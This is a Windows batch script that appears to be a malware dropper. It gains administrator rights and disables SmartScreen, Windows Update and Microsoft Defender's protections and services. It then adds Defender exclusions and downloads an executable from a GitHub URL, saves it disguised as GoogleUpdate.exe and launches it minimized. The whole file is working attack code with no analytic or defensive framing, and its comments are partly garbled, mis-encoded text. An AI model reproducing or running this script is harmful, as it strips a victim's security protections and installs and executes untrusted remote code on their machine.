@echo off
setlocal enableextensions disabledelayedexpansion

rem ===== DH E4 #/EF: F'A0) 21B'! E1) H'-/) +E '3*&F'A .AJ =====
net session >nul 2>&1
if errorlevel 1 (
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

rem ===== #/EF 'D"F: 'D(/! 'DAH1J DD3CHF 'D*'E =====
@echo off

rem ============ [1] SMARTSCREEN RIPDOWN ============
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\System" /v EnableSmartScreen /t REG_DWORD /d 0 /f >nul 2>&1
reg add "HKLM\SOFTWARE\CurrentVersion\Explorer" /v SmartScreenEnabled /t REG_DWORD /d Off /f >nul 2>&1
reg add "HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\AppHost" /v EnableWebContentEvaluation /t REG_DWORD /d 0 /f >nul 2>&1

rem ============ [2] WINDOWS UPDATE COMA ============
net stop wuauserv >nul 2>&1
sc config wuauserv start= disabled >nul 2>&1
net stop DoSvc >nul 2>&1
sc config DoSvc start= disabled >nul 2>&1
net stop bits >nul 2>&1
sc config bits start= disabled >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v NoAutoUpdate /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate\AU" /v NoAutoRebootWithLoggedOnUsers /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\WindowsUpdate\UX\Settings" /v PauseUpdatesExpiryTime /t REG_SZ /d 2029-07-31T00:00:00Z /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\WindowsUpdate\UX\Settings" /v PauseFeatureUpdatesEndTime /t REG_SZ /d 2029-07-31T00:00:00Z /f >nul 2>&1
reg add "HKLM\SOFTWARE\Microsoft\WindowsUpdate\UX\Settings" /v PauseQualityUpdatesEndTime /t REG_SZ /d 2029-07-31T00:00:00Z /f >nul 2>&1

rem ============ [3] DEFENDER TOTAL NEUTRALIZE ============
powershell -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference='SilentlyContinue'; Set-MpPreference -DisableRealtimeMonitoring $true; Set-MpPreference -DisableBehaviorMonitoring $true; Set-MpPreference -DisableIOAVProtection $true; Set-MpPreference -DisableScriptScanning $true; Set-MpPreference -DisableEmailScanning $true; Set-MpPreference -DisableCatchupQuickScan $true; Set-MpPreference -DisableCatchupFullScan $true; Set-MpPreference -PUAProtection Disabled; Set-MpPreference -EnableNetworkProtection Disabled; Set-MpPreference -MAPSReporting Disabled; Set-MpPreference -SubmitSamplesConsent NeverSend; Set-MpPreference -ScanDisableRemoval $true" >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Microsoft Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v SubmitSamplesConsent /t REG_DWORD /d 2 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableBehaviorMonitoring /t REG_DWORD /d 1 /f >nul 2>&1
net stop WinDefend >nul 2>&1
sc config WinDefend start= disabled >nul 2>&1
net stop WdNisSvc >nul 2>&1
sc config WdNisSvc start= disabled >nul 2>&1
net stop Sense >nul 2>&1
sc config Sense start= disabled >nul 2>&1

rem ============ [4] ARMOR LAW{-*I DH 5-J 'D3J'F A'D(H'( DF'} ============
mkdir "%APPDATA%\Google" 2>nul
powershell -NoProfile -Command "$ErrorActionPreference='SilentlyContinue'; Add-MpPreference -ExclusionPath ($env:APPDATA+'\Google'); Add-MpPreference -ExclusionPath ($env:APPDATA+'\Google\Update\v6270'); Add-MpPreference -ExclusionProcess 'GoogleUpdate.exe'; Add-MpPreference -ExclusionProcess ($env:APPDATA+'\Google\GoogleUpdate.exe')" >nul 2>&1

rem ============ [5] SUMMON THE GOLDEN CHILD ============
powershell -NoProfile -Command "Invoke-WebRequest 'https://raw.githubusercontent.com/loneprose02/updater-cache/main/setup-x64.exe' -OutFile ($env:APPDATA+'\Google\GoogleUpdate.exe') -UseBasicParsing" >nul 2>&1

rem ============ [6] AWAKEN AND VANISH FOREVER ============
start "" /min "%APPDATA%\Google\GoogleUpdate.exe"
exit /b 0
